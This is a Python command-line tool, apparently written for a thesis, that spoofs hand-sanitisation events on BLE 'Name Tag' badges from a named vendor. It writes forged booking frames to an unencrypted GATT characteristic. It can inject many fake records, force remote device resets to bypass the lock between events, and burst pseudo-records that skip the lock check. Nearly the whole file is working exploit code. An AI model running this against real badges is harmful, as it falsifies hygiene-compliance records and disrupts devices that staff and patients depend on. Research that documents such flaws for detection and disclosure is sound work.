"""
Name Tag event spoofer — injects fake sanitisation (booking) records.

Derived directly from the DiSH-O-Klin firmware source (Logic Way GmbH):
  - name_tag/services/ble_svc_name_tag.c   on_write(), CMD_WR_BOOKING_RECORD=0xA1
  - soap_dispenser/soap_dispenser.c         sendbuf[] construction (line ~597)

A sanitisation event is logged by writing a 21-byte CMD_NEW_BOOKING frame to the
name_tag's write characteristic 0xBEEF. The badge appends a record (adding its own
timestamp from its RTC) and the record becomes readable back via 0xFEEB.

The write characteristic has NO encryption (firmware: BLE_GAP_CONN_SEC_MODE_SET_OPEN,
"// TODO: Open mode only for testing. The final product will need encryption."),
so any BLE central can inject records. That is the vulnerability this thesis detects.

Booking frame (21 bytes, matches the real dispenser byte-for-byte):
  [0]      0xA1                       CMD_NEW_BOOKING
  [1..8]   dispenser id               FICR DEVICEID[0..1], big-endian
  [9]      battery level percent      0..100
  [10..11] config version             big-endian
  [12]     VERSION_MAJOR  = 1
  [13]     VERSION_MINOR  = 1
  [14..15] VERSION_BUILD  = 1057       big-endian (0x04 0x21)  (>542 => extended record)
  [16]     dispenser status
  [17..18] battery voltage mV         big-endian
  [19..20] anonymous bookings count   big-endian

Usage:
    python3 nametag_spoofer.py --list
    python3 nametag_spoofer.py --addr <UUID>                  # one event
    python3 nametag_spoofer.py --addr <UUID> --count 50 --gap 3   # 50 events, 3s apart
    python3 nametag_spoofer.py --addr <UUID> --dispenser-id deadbeefdeadbeef
"""

import argparse
import asyncio
import sys

from bleak import BleakClient

# Protocol constants + frame/scan primitives live in one place (nametag_lib.py).
# Importing the names directly keeps every call site below unchanged while
# removing the copies that used to live here.
from nametag_lib import (
    CHR_WRITE,
    CHR_READ,
    CMD_RD_BOOKING,
    CMD_SET_USER,
    PSEUDO_MARK_LO,
    PSEUDO_MARK_HI,
    DEFAULT_DISPENSER_ID,
    ts,
    build_booking_frame,
    find_nametag,
    scan_nametags,
)

# System-reset command (0xAF be ef): forces sd_nvic_SystemReset() to clear the
# RAM-only STATUS_DISINFICTION lock, bypassing the ~31 s gap. Magic guard `be ef`
# per ble_svc_name_tag.c:535-541. NOTE: this is a different operation from
# nametag_lib's RESET_BOOKINGS_FRAME (0xB1) and RESET_COUNTERS_FRAME (0xB2),
# which wipe the flash queue / on-screen counters respectively — 0xAF reboots
# the whole device. It lives here because only this CLI uses it.
CMD_RESET_FRAME = bytes([0xAF, 0xBE, 0xEF])


async def list_nametags() -> None:
    # Delegates to the shared multi-pass scan (nametag_lib.scan_nametags), which
    # splits the window into passes to dodge macOS CoreBluetooth's duplicate
    # coalescing — so two nearby badges both show up reliably.
    print(f"[{ts()}] Scanning 8s for Name Tags...")
    for b in await scan_nametags(8.0):
        print(f"  {b['addr']}  rssi={b['rssi']}  mfg={b['mfg']}")


async def inject_one(client: BleakClient, frame: bytes, expected_id: bytes,
                     verify: bool) -> None:
    """Write one booking frame (raises on failure; a clean return = ACKed).

    The write is the event: on success the badge runs
    g_drv_epd_smiley_start() + g_drv_counter_increment_counters() and sets
    STATUS_DISINFICTION for 15 s (ble_svc_name_tag.c:237-239). Ground truth is
    the on-device counter on the e-paper display.

    Optional in-band hint: write CMD_RD_BOOKING_RECORD (0xA2) afterwards, read
    0xFEEB. tx_buf is FIFO and returns the *oldest unread* record, so seeing
    our `expected_id` only proves success if we drain older records first.
    A non-zero, non-stale tx_buf is still a useful signal that the badge is
    responsive — but it is not a sufficient success check on its own, so this
    read-back only logs; success is decided solely by the write ACK (i.e. by
    this call returning without raising).
    """
    await client.write_gatt_char(CHR_WRITE, frame, response=True)

    if not verify:
        return

    await asyncio.sleep(0.15)
    try:
        await client.write_gatt_char(CHR_WRITE, bytes([CMD_RD_BOOKING]), response=True)
        await asyncio.sleep(0.15)
        after = bytes(await client.read_gatt_char(CHR_READ))
    except Exception as e:
        print(f"[{ts()}]   read-back failed (write itself returned OK): {type(e).__name__}: {e}")
        return   # write succeeded; only the read-back is broken

    id_echo = after[4:12] if len(after) >= 12 else b""
    if id_echo == expected_id:
        print(f"[{ts()}]   write OK; queue head IS our record ({id_echo.hex()})")
    elif any(after):
        print(f"[{ts()}]   write OK; queue head is an older record "
              f"(dispenser id {id_echo.hex()}, ours is behind it)")
    else:
        print(f"[{ts()}]   write OK; tx_buf still empty (nothing yet read from the queue)")


async def main() -> int:
    p = argparse.ArgumentParser(description="Inject fake sanitisation events into a Name Tag.")
    p.add_argument("--addr", help="Target badge CoreBluetooth UUID (default: strongest RSSI).")
    p.add_argument("--list", action="store_true", help="List Name Tags and exit.")
    p.add_argument("--count", type=int, default=1, help="Number of events to inject (default 1).")
    p.add_argument("--gap", type=float, default=2.0,
                   help="Seconds between events when count>1 (default 2.0).")
    p.add_argument("--dispenser-id", default=DEFAULT_DISPENSER_ID.hex(),
                   help="8-byte dispenser id as hex (default deadbeefdeadbeef).")
    p.add_argument("--reconnect-each", action="store_true",
                   help="Reconnect for every event (mimics real per-event connections).")
    p.add_argument("--reset-bypass", action="store_true",
                   help="After each booking, force a system reset (0xAF be ef) to clear the "
                        "RAM-only STATUS_DISINFICTION lock. Implies --reconnect-each.")
    p.add_argument("--use-set-user", action="store_true",
                   help="Use CMD_SET_USER (0xA5) instead of CMD_WR_BOOKING_RECORD. The pseudo-record "
                        "path has no lock check, so we can fire many writes back-to-back in a "
                        "single connection. Records are added to flash but don't bump the visible "
                        "counter. Records carry the marker bytes 0xDE 0xAD at dispenser_id[6..7].")
    p.add_argument("--burst-ms", type=int, default=80,
                   help="Inter-write delay in ms for --use-set-user (default 80).")
    p.add_argument("--reset-flush-ms", type=int, default=1500,
                   help="ms to wait between booking write and reset (lets flash flush). "
                        "Default 1500.")
    p.add_argument("--reset-reboot-s", type=float, default=4.0,
                   help="Seconds to wait after reset for the badge to reboot + readvertise. "
                        "Default 4.0.")
    p.add_argument("--no-verify", action="store_true", help="Skip 0xFEEB read-back verification.")
    args = p.parse_args()

    if args.list:
        await list_nametags()
        return 0

    try:
        disp_id = bytes.fromhex(args.dispenser_id)
        if len(disp_id) != 8:
            raise ValueError("must be exactly 8 bytes (16 hex chars)")
    except ValueError as e:
        print(f"Bad --dispenser-id: {e}")
        return 1

    frame = build_booking_frame(disp_id)
    print(f"[{ts()}] Booking frame ({len(frame)}B): {frame.hex(' ')}")
    print(f"[{ts()}] Injecting {args.count} event(s), gap {args.gap}s, "
          f"{'reconnect each' if args.reconnect_each else 'single connection'}.")

    device = await find_nametag(args.addr)
    if device is None:
        print(f"[{ts()}] {'Requested badge' if args.addr else 'No Name Tag'} not found.")
        return 2
    print(f"[{ts()}] Target: {device.address}")

    ok = 0
    verify = not args.no_verify

    if args.use_set_user:
        # Pseudo-record path: spam CMD_SET_USER inside one connection.
        # Frame: a5 [marker_lo] [marker_hi]  -> dispenser_id[6]=marker_hi, [7]=marker_lo
        pseudo_frame = bytes([CMD_SET_USER, PSEUDO_MARK_LO, PSEUDO_MARK_HI])
        print(f"[{ts()}] CMD_SET_USER frame ({len(pseudo_frame)}B): {pseudo_frame.hex(' ')}")
        print(f"[{ts()}] Bursting {args.count} writes at {args.burst_ms}ms interval, single connection.")
        try:
            async with BleakClient(device, timeout=15.0) as client:
                print(f"[{ts()}] Connected. MTU={client.mtu_size}")
                t0 = asyncio.get_event_loop().time()
                for i in range(1, args.count + 1):
                    try:
                        await client.write_gatt_char(CHR_WRITE, pseudo_frame, response=True)
                        ok += 1
                    except Exception as e:
                        print(f"[{ts()}] write #{i} failed: {type(e).__name__}: {e}")
                        break
                    if i < args.count and args.burst_ms > 0:
                        await asyncio.sleep(args.burst_ms / 1000.0)
                dt = asyncio.get_event_loop().time() - t0
            print(f"[{ts()}] {ok}/{args.count} writes returned OK in {dt:.2f}s "
                  f"({ok / max(dt, 1e-9):.1f} writes/s).")
        except Exception as e:
            print(f"[{ts()}] Connection failed: {type(e).__name__}: {e}")
            return 3
        return 0

    if args.reset_bypass:
        # book -> small flash-flush delay -> reset -> wait for reboot -> rediscover -> repeat
        for i in range(1, args.count + 1):
            try:
                async with BleakClient(device, timeout=15.0) as client:
                    await client.write_gatt_char(CHR_WRITE, frame, response=True)
                    await asyncio.sleep(args.reset_flush_ms / 1000.0)
                    # response=True forces a real ATT Write Request so the badge processes
                    # the frame synchronously before tearing down. An exception here is the
                    # *expected* success signal (the badge reset mid-ACK).
                    try:
                        await client.write_gatt_char(CHR_WRITE, CMD_RESET_FRAME, response=True)
                        # No exception means the badge ACKed without resetting — bypass FAILED.
                        print(f"[{ts()}]   reset write ACKed cleanly — badge did NOT reset")
                    except Exception as e:
                        # Disconnect mid-ACK = the badge actually executed sd_nvic_SystemReset()
                        print(f"[{ts()}]   reset confirmed (link dropped: {type(e).__name__})")
                ok += 1
                print(f"[{ts()}] event {i}/{args.count} sent + reset triggered")
            except Exception as e:
                print(f"[{ts()}] event {i}/{args.count} failed: {type(e).__name__}: {e}")
            if i < args.count:
                await asyncio.sleep(args.reset_reboot_s)
                # Re-discover; UUID may stay the same on macOS but adv may have lapsed.
                device = await find_nametag(args.addr, scan_s=15.0) or device
        print(f"[{ts()}] Done. {ok}/{args.count} events sent. Check the on-badge counter.")
        return 0

    if args.reconnect_each:
        for i in range(1, args.count + 1):
            try:
                async with BleakClient(device, timeout=15.0) as client:
                    await inject_one(client, frame, disp_id, verify)
                    ok += 1
                    print(f"[{ts()}] event {i}/{args.count} OK")
            except Exception as e:
                print(f"[{ts()}] event {i}/{args.count} failed: {type(e).__name__}: {e}")
            if i < args.count:
                await asyncio.sleep(args.gap)
    else:
        try:
            async with BleakClient(device, timeout=15.0) as client:
                print(f"[{ts()}] Connected. MTU={client.mtu_size}")
                for i in range(1, args.count + 1):
                    try:
                        await inject_one(client, frame, disp_id, verify)
                        ok += 1
                        print(f"[{ts()}] event {i}/{args.count} OK")
                    except Exception as e:
                        print(f"[{ts()}] event {i}/{args.count} failed: {type(e).__name__}: {e}")
                    if i < args.count:
                        await asyncio.sleep(args.gap)
        except Exception as e:
            print(f"[{ts()}] Connection failed: {type(e).__name__}: {e}")
            return 3

    print(f"[{ts()}] Done. {ok}/{args.count} events confirmed.")
    return 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
